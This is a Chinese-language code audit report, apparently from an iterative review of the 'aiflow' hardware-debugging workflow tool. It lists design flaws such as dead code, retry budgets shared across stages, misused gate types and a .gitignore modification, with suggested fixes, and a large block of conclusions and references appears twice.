`PROGRESS.md` §1 明确记录：“目标板 HC32L110（通过 JLink 连 Windows）”，而 aiflow 的主开发环境是 **Ubuntu 22.04**。`debug_jlink._find_jlink_exe` 的查找顺序是：profile 的 `jlink_path` → 从 `uv4_path` 推导 → `shutil.which("JLink.exe")` / `which("JLinkExe")` → Windows 默认路径 → Linux `/opt/SEGGER/JLink/JLinkExe`。在 Ubuntu 上，`JLink.exe` 不存在，`JLinkExe` 可能不存在，`/opt/SEGGER/JLink/JLinkExe` 可能不存在——**自动执行几乎必然失败**，然后降级到 gate。但 `except Exception` 的错误信息是否包含 `"not found"` 取决于 `_find_jlink_exe` 返回 None 后的 `make_failure` 消息（`"JLink executable not found. Set debug.jlink_path in profile."`），这个字符串包含 `"not found"`，所以会降级到 gate。**降级路径是正确的**，但用户和 CC 看到的是“请在 Windows 侧执行以下脚本”，而不知道“为什么自动执行失败”。更严重的是：如果用户在 profile 中误配了 `jlink_path` 指向一个不存在的路径，`run_jlink_script` 会返回 `make_failure`，错误信息**不含 `"not found"`**（可能是 `"cannot exec UV4"` 或其他），`elif` 不匹配，**代码会继续往下走到 gate**——这实际上是“静默降级”，但错误没有记录到 `state_dict` 的 `warnings` 中。

**严重度：中高。** 修复方向：在降级到 gate 之前，把 `r.errors` 记录到 `state_dict.setdefault("warnings", []).append(...)`，让 CC 和用户看到自动执行失败的原因。同时，`PROGRESS.md` 的“Windows 侧手动执行”是当前的真实工作流，`user_execute_script` 的自动执行分支应该被**显式文档化**为“在 Linux 主机上预期失败，降级到人工”。

### 新增 R8-3：`analyze_crash` 的 evidence 拼接逻辑混乱，存在**遗留死代码**和**证据与症状混入同一参数**的设计缺陷

`debug_crash_nodes.node_analyze_crash` 的关键片段：

```python
# 采集 evidence 时明确说"不把 fragment 拼进 text"
for req in requests:
    entry, fragment = _collect_one_evidence(req, profile_path, state_dict)
    evidence_package["sources"].append(entry)
    # 注意：这里不再把 fragment 拼进 text，防止干扰日志正则

# ... 后面又构造 evidence_context
evidence_context = ""
for src in evidence_package["sources"]:
    if src.get("ok") and src.get("raw"):
        evidence_context += f"\n\n=== [{src['source']}] 物理现场寄存器/堆栈 ===\n{src['raw']}"

# 然后有一段"如果 text 以 jlink 开头，清除 jlink 部分"
actual_log_text = text
if evidence_context and text.startswith("\n\n=== [jlink]"):
    actual_log_text = text.split("\n\n=== [jlink]")[0]  # ← 死代码：text 从未被拼入 jlink

# 最后把 evidence 拼进 symptom
llm_symptom = f"{combined_symptom}\n\n【注意】...请结合以下寄存器数据进行分析：{evidence_context}"
llm_result = llm.analyze_crash_logs(actual_log_text, symptom=llm_symptom)
```

**三处问题**：
1. **`text.startswith("\n\n=== [jlink]")` 是死代码**：`_collect_one_evidence` 明确不把 fragment 拼进 `text`，`text` 只来自 `log_path` 或空日志的提示字符串，**永远不会以 `\n\n=== [jlink]` 开头**。这段代码是早期版本的遗留，没有随“不拼 fragment”的改动清理。
2. **evidence 被拼进 `symptom` 而不是独立的 evidence 参数**：`llm.analyze_crash_logs(logs_text, symptom=...)` 的 `symptom` 参数语义是“用户报告的症状”，但这里被塞入了“硬件背景 + 症状 + 注意 + 寄存器数据”的混合文本。`analyze_crash_logs` 内部把 `symptom` 拼进 user prompt 的 `"Symptom reported by user: {symptom}"`，LLM 会看到“Symptom reported by user: [硬件背景]... [注意]... [寄存器数据]...”，**症状与证据的边界完全丢失**。这是一个**接口设计上的偷懒**——`analyze_crash_logs` 应该有一个独立的 `evidence` 参数，或者接受结构化的 `{"symptom": ..., "evidence": [...]}`。
3. **`symptom` 变量在函数中被重复赋值**：先 `symptom = state_dict["params"].get("symptom", "")`，后面又一次 `symptom = state_dict["params"].get("symptom", "")`，中间没有修改。这是无害的冗余，但说明代码经历过多次修改，清理不彻底。

**严重度：中。** 修复方向：删除死代码；给 `analyze_crash_logs` 增加 `evidence: str = ""` 参数，把 evidence 作为独立的 `<untrusted_data source="evidence">` 块传入，而不是拼进 symptom。

### 新增 R8-4：`collect_evidence` 的串口“自动救场”提示**污染日志文本**，LLM 分析时会看到非硬件内容

`debug_crash_nodes.node_collect_evidence`：
```python
logs_text = auto_text + f"\n[Aiflow 自动救场: 配置的 {serial_port} 读不到数据，已自动切换到了 {auto_port}]"
```

这段文本被写入 `service_logs.txt`，后续 `analyze_crash` 读取它并跑 `_CRASH_PATTERNS` 正则、发给 LLM。**`[Aiflow 自动救场: ...]` 是工具内部的状态信息，不是硬件日志**。LLM 可能把它当作日志的一部分，产生“日志中包含自动救场标记”的误解。更隐蔽的是，`_CRASH_PATTERNS` 的 `app_error` 规则匹配 `\bERROR\b|\bcritical\b`，如果救场文本包含这些词（当前不包含，但未来可能），会**误报 crash 命中**。

**严重度：中。** 修复方向：自动救场的信息应该写入 `collect.serial_fallback` 字段（结构化数据），而不是拼进 `logs_text`。日志文本应保持“纯粹的硬件输出”。

### 新增 R8-5：`gate_type` 语义滥用——`review_diff` 被用于“执行脚本”（`g-jlink-exec`）和“物理证据”（`g-physical`），`gate.py` 的 6 种类型只用了 1 种

`gate.py` 定义了 6 种 gate_type：`review_diff`、`conflict_strategy`、`push_approval`、`gap_answer`、`hardware_anomaly`、`workspace_override`。但节点层的实际使用：
- `debug_crash_nodes.review_gate` → `review_diff`（合理）
- `mcu_nodes.user_execute_script` → `review_diff`（**语义不符**：这是“执行脚本并回填输出”，不是“审阅 diff”）
- `physical_nodes.collect_physical` → `review_diff`（**语义不符**：这是“提供图片”，不是“审阅 diff”）
- `qt_debug_nodes.review_diff` → `review_diff`（合理）
- `git_merge_nodes.strategy_gate` → `conflict_strategy`（合理）
- `git_merge_nodes.push_gate` → `push_approval`（合理）

`hardware_anomaly` 和 `workspace_override` **从未被使用**。`review_diff` 被滥用于 3 种不同语义的 gate，`gate.validate_answer` 的 `_ALLOWED_VALUES["review_diff"] = {"accept", "reject", "edit"}` 会被用于“执行脚本”和“物理证据”——`edit` 选项对“提供图片”毫无意义。

**严重度：中。** 这与 R4-4（`validate_answer` 未接线）叠加：不仅 validate_answer 没被调用，gate_type 的语义本身也被滥用。修复方向：`user_execute_script` 应该用 `hardware_anomaly` 或新增一个 `script_execution` 类型；`collect_physical` 应该用 `hardware_anomaly`（它的 `_REQUIRED_EXTRA_KEYS` 是 `("note",)`，可以扩展为 `("image_path", "question")`）。

### 新增 R8-6：`apply_strategy` 的 `ai_suggest` 是**空选项**——gate 给了选项，但实现是“当作 manual 处理”

`git_merge_nodes.node_apply_strategy`：
```python
if strategy in ("manual", "ai_suggest"):
    return {"applied": {"count": 0, "manual": True, "strategy": strategy}}
```

`strategy_gate` 的选项里有 `{"value": "ai_suggest", "label": "看 AI 建议"}`，但 `apply_strategy` 对 `ai_suggest` 的处理是 **“什么都不做，当作 manual”**。用户选了“看 AI 建议”，系统返回“需手动解决”，没有任何 AI 建议。这是一个**功能缺失但 UI 暴露了入口**的典型问题。

**严重度：中。** 修复方向：要么实现 AI 建议（用 LLM 生成冲突解决建议），要么从 `strategy_gate` 的选项里移除 `ai_suggest`，避免误导用户。

---

## 【最新结论】（Round 8 续）

### 结论 AJ（高）：`apply_patch` 的失败路径不携带 `backup_dir`/`backup_manifest`，且 `_restore_applied_backup` 以 `ok` 为门槛，导致**部分失败时备份永远不会被恢复**

三层保护叠加失效：节点失败时不返回备份信息 → `_restore_applied_backup` 检查 `if not ap.get("ok"): return` → 脏工作区被带进下一轮 `propose_fix`。对 `git apply` 中途失败和非 Git 的 `apply_unified_diff` 部分失败尤其危险。这是结论 F（副作用幂等）在补丁应用路径上的**可复现缺口**，与 R4 的 `text_patch.py` 非原子性同源。**严重度：高。**

### 结论 AK（高）：`verify` 与 `build_cross` 共享 `retry_counts["propose_fix"]`，重试预算互相蚕食

`runner._apply_retry` 以 `target`（`"propose_fix"`）为 key 计数，`verify` 和 `build_cross` 都回退到同一 target，导致 build 阶段用掉的次数会“吃掉”verify 的重试机会。用户会看到“自动重试已用尽”，但 verify 一次都没重试。**严重度：高。** 与 R1-2（checkpoint 语义）相关，但更具体、更易修复：把 retry key 改为 `(target, retry_kind)` 或让 verify 用独立计数键。

### 结论 AL（中高）：`generate_breakpoint_script` 的 `snippets` 永远为空，LLM 生成 JLink 脚本时无代码上下文

`retrieved` 中没有 `text`/`snippets_text` 键，`snippets` 恒为 `""`。与 `propose_fix` 节点从 `retrieved["results"]` 拼接 snippet 的做法不一致。**严重度：中高。** 这是“懂硬件的 Agent”承诺在 MCU 链路的一次实质性削弱。

### 结论 AM（中高）：`user_execute_script` 的自动执行在 Linux 主机上预期失败，降级到人工是正确路径，但失败原因未记录到 warnings

`_find_jlink_exe` 在 Ubuntu 上找不到 Windows 的 `JLink.exe`，`run_jlink_script` 返回 `make_failure`，代码降级到 gate。降级本身正确，但错误信息未进 `warnings`，用户/CC 看不到“为什么自动执行没跑起来”。若 `jlink_path` 误配为不存在的路径，错误字符串不含 `"not found"`，`elif` 不匹配，**静默降级且无任何记录**。**严重度：中高。**

### 结论 AN（中）：`analyze_crash` 中 evidence 被拼进 `symptom` 参数，且存在死代码

`text.startswith("\n\n=== [jlink]")` 是永远为 False 的死代码（`text` 从未被拼入 jlink 片段）。evidence 被塞进 `llm_symptom`，LLM 看到“Symptom reported by user: [硬件背景]… [寄存器数据]…”，症状与证据边界丢失。**严重度：中。** 需给 `analyze_crash_logs` 增加独立的 `evidence` 参数。

### 结论 AO（中）：`collect_evidence` 的“自动救场”提示写进日志文本，污染 LLM 输入并可能触发误报

`[Aiflow 自动救场: ...]` 被拼进 `logs_text` 并落入 `service_logs.txt`。当前不匹配 `_CRASH_PATTERNS`，但属于“工具内部状态混入硬件日志”的设计缺陷。**严重度：中。**

### 结论 AP（中）：`review_diff` 被滥用于三种语义（审 diff / 执行脚本 / 提供图片），`hardware_anomaly` 与 `workspace_override` 从未使用

`gate.py` 定义 6 种类型，实际只用了 2 种（`review_diff`、`conflict_strategy`、`push_approval`），且 `review_diff` 承担了不相符的语义。与 R4-4（`validate_answer` 未接线）叠加，gate 协议在节点层是“名义存在”。**严重度：中。**

### 结论 AQ（中）：`git_merge` 的 `ai_suggest` 选项是空壳，UI 暴露了未实现的能力

`apply_strategy` 对 `ai_suggest` 返回 `manual=True`，无任何 AI 建议。**严重度：中。** 要么实现，要么从选项移除。

### 结论 AR（低，但值得记录）：`skills/analyze_crash/prompt.md` 与 `skills/propose_fix/prompt.md` 的质量高于 `skills/classify_symptom/prompt.md` 的契约强度

`analyze_crash` 的 prompt 有“STRICT THINKING PROCESS（Fast Track → Slow Track）”的分步指引，`propose_fix` 的 prompt 有“STRICT RULES：只改相关代码、不重构、输出 unified diff”。这两个 prompt 的约束是**行为级**的。`classify_symptom` 的 prompt 只列了标签说明和输出 JSON 格式，**没有要求模型在不确定时返回 `unknown` 的显式规则**，也没有“如果症状跨多个标签，全部列出”的指引。结合 R5-6（tags 二元信任）和结论 W，`classify_symptom` 是三条 prompt 中最弱的一条，而它恰恰是“防硬编码”战役的核心。**严重度：低（但影响面广）。**

---

## 【外部参考】

**【外部参考 34｜工作流节点的幂等契约：副作用节点应声明 side_effect 级别，补偿由 runner 统一调度】**
Temporal 的 Activity 语义：Activity 默认 at-least-once，**Activity 必须幂等**；Temporal 提供 `ActivityOptions` 的 `RetryPolicy`（`MaximumAttempts`、`NonRetryableErrorTypes`），并建议“用 idempotency key 让副作用可去重”。AWS Durable Execution 的“step”语义：重放时返回 checkpointed 结果，但副作用由业务逻辑保证幂等。**与本项目比对**：aiflow 的 `apply_patch` 已有 `backup_manifest` 这个“补偿数据”，但失败路径不返回它，`_restore_applied_backup` 又以 `ok` 为门槛。这与 Temporal 的“Activity 失败时由框架调用补偿”的模式相反——aiflow 把补偿的责任留给了节点的“成功返回”，而失败时补偿信息丢失。修复方向：节点返回 `applied_patch` 时**无论成功失败都携带 `backup_dir`/`backup_manifest`/`side_effects_started`**，`_restore_applied_backup` 检查 `side_effects_started` 而非 `ok`。

**【外部参考 35｜重试计数应按 (node, reason) 隔离，避免不同失败路径共享预算】**
工作流引擎（Temporal、Airflow、Prefect）的重试策略通常绑定到**具体的 task/activity 实例**，而不是“回退目标”。Temporal 的 `RetryPolicy` 是 per-Activity 的，`MaximumAttempts` 不会在“build activity”和“verify activity”之间共享。**与本项目比对**：aiflow 的 `retry_counts` 以 `target`（`"propose_fix"`）为 key，导致 `build_cross` 和 `verify` 共享预算。这是一个**计数语义的建模错误**——retry 的“单位”应该是“失败原因/失败节点”，而不是“回退目标”。修复方向：`counts[(target, retry_kind)] = cnt`，`retry_kind` 由节点在 `_retry_from` 中声明（如 `"build"` / `"verify"`）。

**【外部参考 36｜LLM prompt 的“结构化输入分区”优于“把证据拼进症状”】**
Anthropic 的 prompt engineering 指南强调“把不同类型的信息放在独立的 XML 标签中”（`<untrusted_data>`、`<evidence>`、`<symptom>`），让模型能区分“用户说了什么”和“系统采集了什么”。`analyze_crash_logs` 已经把日志放在 `<untrusted_data source="system_logs">` 中，这是正确的方向，但 evidence 被拼进 `symptom` 参数，破坏了分区。**与本项目比对**：`analyze_crash_logs(logs_text, symptom=...)` 的签名应该扩展为 `analyze_crash_logs(logs_text, symptom="", evidence="")`，`evidence` 以 `<untrusted_data source="evidence">` 包裹，与日志分区。这与项目已有的脱敏/注入防护哲学一致（“untrusted_data” 包裹）。

**【外部参考 37｜Gate 类型语义：每种 gate 应有独立的 answer schema 和 UI 语义】**
GitHub Actions 的 `environment` gate、GitLab 的 `manual job`、Temporal 的 `Signal` 都是**语义明确的 gate**：`environment` 是“部署审批”，`manual job` 是“人工触发”，`Signal` 是“外部事件”。它们的 answer schema 不与“diff 审阅”共享。**与本项目比对**：aiflow 的 `gate.py` 定义了 6 种类型，但节点层把“执行脚本”和“提供图片”都塞进 `review_diff`。`review_diff` 的 `_ALLOWED_VALUES` 是 `{"accept", "reject", "edit"}`，对“提供图片”来说 `edit` 无意义。修复方向：`collect_physical` 用 `hardware_anomaly`（扩展 `_REQUIRED_EXTRA_KEYS` 为 `("image_path", "question")`），`user_execute_script` 用 `hardware_anomaly` 或新增 `script_execution`。

**【外部参考 38｜`classify_symptom` 的 prompt 应包含“不确定时返回 unknown”和“多标签全部列出”的显式规则】**
零样本分类的最佳实践（OpenAI、Anthropic 的 classification guides）建议：① 提供“unknown/other”类别；② 明确“如果输入同时匹配多个类别，全部列出”；③ 提供“置信度低时优先 unknown”的指引。`classify_symptom` 的 prompt 列出了 `unknown` 但**没有说明何时使用它**，也没有“多标签全部列出”的指引。结合 R5-6（tags 二元信任）和结论 W（无 schema 校验），这是“防硬编码”战役中最薄弱的环节。**与本项目比对**：`skills/classify_symptom/prompt.md` 应在输出要求前增加：“If the symptom clearly matches multiple tags, list all of them. If you are not confident (e.g., the description is too vague), return `['unknown']` rather than guessing.”

**【外部参考 39｜`serial_read` 的“自动救场”信息应作为结构化元数据返回，而非拼入日志】**
串口采集工具（如 `pyserial` 的示例、`miniterm`）在“端口无数据”时通常返回空字符串 + 错误码，而不是在日志中注入“已切换到其他端口”的提示。结构化元数据（`fallback_from`、`fallback_to`、`reason`）是让调用方决定如何呈现的方式。**与本项目比对**：`collect_evidence` 把 `[Aiflow 自动救场: ...]` 拼进 `logs_text`，污染了 LLM 的输入。修复方向：返回 `collect.serial_fallback = {"from": serial_port, "to": auto_port, "reason": "no data on configured port"}`，日志文本保持纯净。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R3-6（token_used 空壳） | **部分修正** | `analyze_crash` / `propose_fix` 已接 `token_used_delta`；`generate_breakpoint_script` / `collect_physical` 未接 |
| R3-1 / 结论 F（副作用幂等） | **证实为结论 AJ（高）** | `apply_patch` 失败不返回 backup；`_restore_applied_backup` 以 `ok` 为门槛 |
| R1-2（checkpoint 语义） | **具体化为结论 AK（高）** | `verify` 与 `build_cross` 共享 `retry_counts["propose_fix"]` |
| R4-4（`validate_answer` 未接线） | **叠加结论 AP** | gate_type 语义滥用，`review_diff` 承担三种语义 |
| R5-6（tags 二元信任） | **叠加结论 AR** | `classify_symptom` prompt 缺“多标签/unknown”显式规则 |
| R8-1（snippets 永远为空） | **新增，结论 AL** | `retrieved` 无 `text`/`snippets_text` 键 |
| R8-2（JLink 自动执行预期失败） | **新增，结论 AM** | Linux 主机找不到 `JLink.exe`，降级无 warnings |
| R8-3（evidence 拼进 symptom + 死代码） | **新增，结论 AN** | `text.startswith("\n\n=== [jlink]")` 死代码 |
| R8-4（自动救场污染日志） | **新增，结论 AO** | `logs_text` 被拼入工具内部提示 |
| R8-5（gate_type 滥用） | **新增，结论 AP** | `user_execute_script` / `collect_physical` 都用 `review_diff` |
| R8-6（`ai_suggest` 空壳） | **新增，结论 AQ** | `apply_strategy` 对 `ai_suggest` 返回 `manual=True` |
| R8-7（`classify_symptom` prompt 弱） | **新增，结论 AR** | prompt 缺多标签/unknown 指引 |

> **下轮优先请求**（若指挥官还有文件）：
> - `aiflow/workflows/*.yaml`（验证节点链与 `_retry_from` 的声明是否与节点实现一致）
> - `tests/` 中与 `apply_patch`、`verify`、`classify_symptom` 相关的测试（验证 R8-1/AJ/AK 是否有测试覆盖）
> - `aiflow/tools/git.py`（`git_apply_strategy` 的备份/回滚语义）
> - `aiflow/tools/telemetry.py`（`service_logs` 的 `since` 参数实现，验证 verify 的 `completed_at` 使用时序是否正确）
>
> 如果指挥官说“文件已发完”，我将按 Final Round 流程，要求查看全量 `AUDIT.md` 历史，然后撰写《项目终极审查与重构指南》。


---

## 【最新结论】（Round 8 续）

### 结论 AJ（高）：`apply_patch` 的失败路径不携带 `backup_dir`/`backup_manifest`，且 `_restore_applied_backup` 以 `ok` 为门槛，导致**部分失败时备份永远不会被恢复**

三层保护叠加失效：节点失败时不返回备份信息 → `_restore_applied_backup` 检查 `if not ap.get("ok"): return` → 脏工作区被带进下一轮 `propose_fix`。对 `git apply` 中途失败和非 Git 的 `apply_unified_diff` 部分失败尤其危险。这是结论 F（副作用幂等）在补丁应用路径上的**可复现缺口**，与 R4 的 `text_patch.py` 非原子性同源。**严重度：高。**

### 结论 AK（高）：`verify` 与 `build_cross` 共享 `retry_counts["propose_fix"]`，重试预算互相蚕食

`runner._apply_retry` 以 `target`（`"propose_fix"`）为 key 计数，`verify` 和 `build_cross` 都回退到同一 target，导致 build 阶段用掉的次数会“吃掉”verify 的重试机会。用户会看到“自动重试已用尽”，但 verify 一次都没重试。**严重度：高。** 与 R1-2（checkpoint 语义）相关，但更具体、更易修复：把 retry key 改为 `(target, retry_kind)` 或让 verify 用独立计数键。

### 结论 AL（中高）：`generate_breakpoint_script` 的 `snippets` 永远为空，LLM 生成 JLink 脚本时无代码上下文

`retrieved` 中没有 `text`/`snippets_text` 键，`snippets` 恒为 `""`。与 `propose_fix` 节点从 `retrieved["results"]` 拼接 snippet 的做法不一致。**严重度：中高。** 这是“懂硬件的 Agent”承诺在 MCU 链路的一次实质性削弱。

### 结论 AM（中高）：`user_execute_script` 的自动执行在 Linux 主机上预期失败，降级到人工是正确路径，但失败原因未记录到 warnings

`_find_jlink_exe` 在 Ubuntu 上找不到 Windows 的 `JLink.exe`，`run_jlink_script` 返回 `make_failure`，代码降级到 gate。降级本身正确，但错误信息未进 `warnings`，用户/CC 看不到“为什么自动执行没跑起来”。若 `jlink_path` 误配为不存在的路径，错误字符串不含 `"not found"`，`elif` 不匹配，**静默降级且无任何记录**。**严重度：中高。**

### 结论 AN（中）：`analyze_crash` 中 evidence 被拼进 `symptom` 参数，且存在死代码

`text.startswith("\n\n=== [jlink]")` 是永远为 False 的死代码（`text` 从未被拼入 jlink 片段）。evidence 被塞进 `llm_symptom`，LLM 看到“Symptom reported by user: [硬件背景]… [寄存器数据]…”，症状与证据边界丢失。**严重度：中。** 需给 `analyze_crash_logs` 增加独立的 `evidence` 参数。

### 结论 AO（中）：`collect_evidence` 的“自动救场”提示写进日志文本，污染 LLM 输入并可能触发误报

`[Aiflow 自动救场: ...]` 被拼进 `logs_text` 并落入 `service_logs.txt`。当前不匹配 `_CRASH_PATTERNS`，但属于“工具内部状态混入硬件日志”的设计缺陷。**严重度：中。**

### 结论 AP（中）：`review_diff` 被滥用于三种语义（审 diff / 执行脚本 / 提供图片），`hardware_anomaly` 与 `workspace_override` 从未使用

`gate.py` 定义 6 种类型，实际只用了 2 种（`review_diff`、`conflict_strategy`、`push_approval`），且 `review_diff` 承担了不相符的语义。与 R4-4（`validate_answer` 未接线）叠加，gate 协议在节点层是“名义存在”。**严重度：中。**

### 结论 AQ（中）：`git_merge` 的 `ai_suggest` 选项是空壳，UI 暴露了未实现的能力

`apply_strategy` 对 `ai_suggest` 返回 `manual=True`，无任何 AI 建议。**严重度：中。** 要么实现，要么从选项移除。

### 结论 AR（低，但值得记录）：`skills/analyze_crash/prompt.md` 与 `skills/propose_fix/prompt.md` 的质量高于 `skills/classify_symptom/prompt.md` 的契约强度

`analyze_crash` 的 prompt 有“STRICT THINKING PROCESS（Fast Track → Slow Track）”的分步指引，`propose_fix` 的 prompt 有“STRICT RULES：只改相关代码、不重构、输出 unified diff”。这两个 prompt 的约束是**行为级**的。`classify_symptom` 的 prompt 只列了标签说明和输出 JSON 格式，**没有要求模型在不确定时返回 `unknown` 的显式规则**，也没有“如果症状跨多个标签，全部列出”的指引。结合 R5-6（tags 二元信任）和结论 W，`classify_symptom` 是三条 prompt 中最弱的一条，而它恰恰是“防硬编码”战役的核心。**严重度：低（但影响面广）。**

---

## 【外部参考】

**【外部参考 34｜工作流节点的幂等契约：副作用节点应声明 side_effect 级别，补偿由 runner 统一调度】**
Temporal 的 Activity 语义：Activity 默认 at-least-once，**Activity 必须幂等**；Temporal 提供 `ActivityOptions` 的 `RetryPolicy`（`MaximumAttempts`、`NonRetryableErrorTypes`），并建议“用 idempotency key 让副作用可去重”。AWS Durable Execution 的“step”语义：重放时返回 checkpointed 结果，但副作用由业务逻辑保证幂等。**与本项目比对**：aiflow 的 `apply_patch` 已有 `backup_manifest` 这个“补偿数据”，但失败路径不返回它，`_restore_applied_backup` 又以 `ok` 为门槛。这与 Temporal 的“Activity 失败时由框架调用补偿”的模式相反——aiflow 把补偿的责任留给了节点的“成功返回”，而失败时补偿信息丢失。修复方向：节点返回 `applied_patch` 时**无论成功失败都携带 `backup_dir`/`backup_manifest`/`side_effects_started`**，`_restore_applied_backup` 检查 `side_effects_started` 而非 `ok`。

**【外部参考 35｜重试计数应按 (node, reason) 隔离，避免不同失败路径共享预算】**
工作流引擎（Temporal、Airflow、Prefect）的重试策略通常绑定到**具体的 task/activity 实例**，而不是“回退目标”。Temporal 的 `RetryPolicy` 是 per-Activity 的，`MaximumAttempts` 不会在“build activity”和“verify activity”之间共享。**与本项目比对**：aiflow 的 `retry_counts` 以 `target`（`"propose_fix"`）为 key，导致 `build_cross` 和 `verify` 共享预算。这是一个**计数语义的建模错误**——retry 的“单位”应该是“失败原因/失败节点”，而不是“回退目标”。修复方向：`counts[(target, retry_kind)] = cnt`，`retry_kind` 由节点在 `_retry_from` 中声明（如 `"build"` / `"verify"`）。

**【外部参考 36｜LLM prompt 的“结构化输入分区”优于“把证据拼进症状”】**
Anthropic 的 prompt engineering 指南强调“把不同类型的信息放在独立的 XML 标签中”（`<untrusted_data>`、`<evidence>`、`<symptom>`），让模型能区分“用户说了什么”和“系统采集了什么”。`analyze_crash_logs` 已经把日志放在 `<untrusted_data source="system_logs">` 中，这是正确的方向，但 evidence 被拼进 `symptom` 参数，破坏了分区。**与本项目比对**：`analyze_crash_logs(logs_text, symptom=...)` 的签名应该扩展为 `analyze_crash_logs(logs_text, symptom="", evidence="")`，`evidence` 以 `<untrusted_data source="evidence">` 包裹，与日志分区。这与项目已有的脱敏/注入防护哲学一致（“untrusted_data” 包裹）。

**【外部参考 37｜Gate 类型语义：每种 gate 应有独立的 answer schema 和 UI 语义】**
GitHub Actions 的 `environment` gate、GitLab 的 `manual job`、Temporal 的 `Signal` 都是**语义明确的 gate**：`environment` 是“部署审批”，`manual job` 是“人工触发”，`Signal` 是“外部事件”。它们的 answer schema 不与“diff 审阅”共享。**与本项目比对**：aiflow 的 `gate.py` 定义了 6 种类型，但节点层把“执行脚本”和“提供图片”都塞进 `review_diff`。`review_diff` 的 `_ALLOWED_VALUES` 是 `{"accept", "reject", "edit"}`，对“提供图片”来说 `edit` 无意义。修复方向：`collect_physical` 用 `hardware_anomaly`（扩展 `_REQUIRED_EXTRA_KEYS` 为 `("image_path", "question")`），`user_execute_script` 用 `hardware_anomaly` 或新增 `script_execution`。

**【外部参考 38｜`classify_symptom` 的 prompt 应包含“不确定时返回 unknown”和“多标签全部列出”的显式规则】**
零样本分类的最佳实践（OpenAI、Anthropic 的 classification guides）建议：① 提供“unknown/other”类别；② 明确“如果输入同时匹配多个类别，全部列出”；③ 提供“置信度低时优先 unknown”的指引。`classify_symptom` 的 prompt 列出了 `unknown` 但**没有说明何时使用它**，也没有“多标签全部列出”的指引。结合 R5-6（tags 二元信任）和结论 W（无 schema 校验），这是“防硬编码”战役中最薄弱的环节。**与本项目比对**：`skills/classify_symptom/prompt.md` 应在输出要求前增加：“If the symptom clearly matches multiple tags, list all of them. If you are not confident (e.g., the description is too vague), return `['unknown']` rather than guessing.”

**【外部参考 39｜`serial_read` 的“自动救场”信息应作为结构化元数据返回，而非拼入日志】**
串口采集工具（如 `pyserial` 的示例、`miniterm`）在“端口无数据”时通常返回空字符串 + 错误码，而不是在日志中注入“已切换到其他端口”的提示。结构化元数据（`fallback_from`、`fallback_to`、`reason`）是让调用方决定如何呈现的方式。**与本项目比对**：`collect_evidence` 把 `[Aiflow 自动救场: ...]` 拼进 `logs_text`，污染了 LLM 的输入。修复方向：返回 `collect.serial_fallback = {"from": serial_port, "to": auto_port, "reason": "no data on configured port"}`，日志文本保持纯净。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R3-6（token_used 空壳） | **部分修正** | `analyze_crash` / `propose_fix` 已接 `token_used_delta`；`generate_breakpoint_script` / `collect_physical` 未接 |
| R3-1 / 结论 F（副作用幂等） | **证实为结论 AJ（高）** | `apply_patch` 失败不返回 backup；`_restore_applied_backup` 以 `ok` 为门槛 |
| R1-2（checkpoint 语义） | **具体化为结论 AK（高）** | `verify` 与 `build_cross` 共享 `retry_counts["propose_fix"]` |
| R4-4（`validate_answer` 未接线） | **叠加结论 AP** | gate_type 语义滥用，`review_diff` 承担三种语义 |
| R5-6（tags 二元信任） | **叠加结论 AR** | `classify_symptom` prompt 缺“多标签/unknown”显式规则 |
| R8-1（snippets 永远为空） | **新增，结论 AL** | `retrieved` 无 `text`/`snippets_text` 键 |
| R8-2（JLink 自动执行预期失败） | **新增，结论 AM** | Linux 主机找不到 `JLink.exe`，降级无 warnings |
| R8-3（evidence 拼进 symptom + 死代码） | **新增，结论 AN** | `text.startswith("\n\n=== [jlink]")` 死代码 |
| R8-4（自动救场污染日志） | **新增，结论 AO** | `logs_text` 被拼入工具内部提示 |
| R8-5（gate_type 滥用） | **新增，结论 AP** | `user_execute_script` / `collect_physical` 都用 `review_diff` |
| R8-6（`ai_suggest` 空壳） | **新增，结论 AQ** | `apply_strategy` 对 `ai_suggest` 返回 `manual=True` |
| R8-7（`classify_symptom` prompt 弱） | **新增，结论 AR** | prompt 缺多标签/unknown 指引 |

> **下轮优先请求**（若指挥官还有文件）：
> - `aiflow/workflows/*.yaml`（验证节点链与 `_retry_from` 的声明是否与节点实现一致）
> - `tests/` 中与 `apply_patch`、`verify`、`classify_symptom` 相关的测试（验证 R8-1/AJ/AK 是否有测试覆盖）
> - `aiflow/tools/git.py`（`git_apply_strategy` 的备份/回滚语义）
> - `aiflow/tools/telemetry.py`（`service_logs` 的 `since` 参数实现，验证 verify 的 `completed_at` 使用时序是否正确）
>
> 如果指挥官说“文件已发完”，我将按 Final Round 流程，要求查看全量 `AUDIT.md` 历史，然后撰写《项目终极审查与重构指南》。


---

# Round 9｜审计批次：配置生成、环境探测与工作流定义（init / doctor / graphs / workflows / install）

## 【文件列表】
- `aiflow/tools/init.py`（项目扫描、项目类型识别、profile 生成）
- `aiflow/doctor/checks.py`（本机/工程/目标板环境检查）
- `aiflow/doctor/report.py`（报告渲染）
- `aiflow/graphs/git_merge.py`（旧版 shim，未注册节点）
- `aiflow/workflows/mcu_debug_crash.yaml`（MCU 闭环定义）
- `aiflow/workflows/qt_debug_crash.yaml`（Qt 闭环定义）
- `install.sh` / `install.ps1`（安装脚本）

> 本轮发现三条直接违背项目核心原则的缺陷（结论 AS/AT/AU），以及工作流 YAML 与节点实现的多处不一致。

---

## 【认知更新】

### 更新 R2-2（`--db` 默认值违背无痕）：**`init_project` 在用户项目的 `.gitignore` 中追加三行，是无痕原则的更直接违背**

`init.py` 的 `init_project`：
```python
if (proj / ".git").exists():
    gitignore_path = proj / ".gitignore"
    ignores = [".aiflow/", ".mcp.json", "CLAUDE.md"]
    existing = ""
    if gitignore_path.exists():
        existing = gitignore_path.read_text(encoding="utf-8")
    to_add = [i for i in ignores if i not in existing]
    if to_add:
        with gitignore_path.open("a", encoding="utf-8") as f:
            ...
            for i in to_add:
                f.write(i + "\n")
```

**这是对 `R-Meta-1（无痕插拔原则）` 的直接违背**。`VISION.md` §3.2 明确说“用户的 Git 仓库里绝对不产生任何多余文件”，`README.md` §1 说“绝不在用户项目目录里生成 `.mcp.json`、`.aiflow/` 等强制配置”。当前代码虽然不生成这些**文件**，但它**修改了用户的 `.gitignore`**，加了三行忽略规则。`git diff` 会显示 `.gitignore` 被修改，用户会看到“aiflow 改了我的文件”——这正是无痕原则要避免的。

